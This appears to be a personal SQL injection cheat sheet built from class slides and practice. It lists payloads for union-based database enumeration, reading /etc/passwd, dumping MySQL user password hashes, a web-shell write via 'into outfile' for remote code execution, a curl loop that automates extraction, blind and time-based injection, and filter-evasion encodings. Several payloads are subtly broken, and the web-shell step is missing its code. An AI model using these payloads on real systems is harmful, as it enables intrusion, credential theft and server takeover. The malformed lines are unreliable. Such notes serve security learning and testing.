# SQL Injection (Useful lines)
```bash
or 1=1-- - '

order by 2-- - '

union select 1-- - '

union select version()-- - '

union select database()-- - '

union select users()-- - '

union select username from users-- - '

union select password from users-- - '

union select password()-- -'
```

# SQL Injection URL (Web case leading to Remote Code Execution)

## Ex. (cod is part of the URL, this varies depending on how the url is structured)

```bash
http//IP/file.php?code=-1 order by 9-- - 

http//IP/file.php?code=-1 union select 1,2,user(),4,5,6,7-- - 

http//IP/file.php?code=-1 union select 1,2,load_file(/etc/passwd),4,5,6,7-- - 

http//IP/file.php?code=-1 union select 1,2,schema_name,4,5,6,7 from information_schema.schemata-- - 

http//IP/file.php?code=-1 union select 1,2,group_concat(column_name),4,5,6,7 from information_schema.columns-- - 

http//IP/file.php?code=-1 union select 1,2,group_concat(column_name),4,5,6,7 from information_schema.columns where table_schema="table"-- -

http//IP/file.php?code=-1 union select 1,2,group_concat(User,0x3a,Password),4,5,6,7 from mysql.user-- - #gives user and password(encrypted->hash))
```
## For remote code execution:

```bash
http//IP/file.php?code=-1 union select 1,2,,4,5,6,7 into outfile "/var/html/something.php-- -

http//IP/something.php?cmd=id
```

## From terminal:

### Encoding: %20 -> space; %22->"; %26 -> &

```bash
clear; for i in $(seq 0 15); do echo "[*] For number i: (curl -s -X GET "http://IP/file.php?cod=-1%20%20union%20select%201,2,group_concat(column_name),4,5,6,7%20from%20information_schema.columns%20where%&20table_schema=%22table%22%20and%20table_name=%22tablename%22%20limit%20$i,1--%20- | grep "body-field" | html2text)"; done
```

# SQL Injection from slides (class)

```bash
SELECT author,title,year FROM books WHERE publisher = ‘Wiley’ OR 1=1--’ and published=1

SELECT author,title,year FROM books WHERE publisher = ‘Wiley’ OR ‘a’=’a’ and published=1

INSERT INTO users (username, password, ID, privs) VALUES (foo’, ‘bar’, 9999, 0)--
#Try also with: 
#foo’)--
#foo’, 1)--
#foo’, 1, 1)--
#foo’, 1, 1, 1)--

#Using different encoding:SELECT ename,sal FROM emp WHERE ename=’marcus’
SELECT ename, sal FROM emp WHERE ename=CHAR(109)+CHAR(97)+CHAR(114)+CHAR(99)+CHAR(117)+CHAR(115)

#'/**/UNION/**/SELECT/**/username,password/**/FROM/**/users--
#SeLeCt, %00SELECT or %53%45%4c%45%43%54

#Blind SQLi:
webpage/page.php?section= regional & id = 19350 'and 1 = 1 -- -
webpage/page.php?section= regional & id = 19350 'and 1 = 0 -- -
webpage/page.php?section= regional & id = 19350 'and ascii (substring (database (, 1,1)) = 116 -- -

#Time-based

webpage/page.php?section= regional & id = 1-SLEEP(10) SELECT * FROM products WHERE id=1-SLEEP(10)
webpage/page.php?section= regional & id = 1; IF SYSTEM_USER='sa' WAIT FOR DELAY '00:00:10' SELECT * FROM products WHERE id=1; IF SYSTEM_USER='sa' WAIT FOR DELAY '00:00:10'
```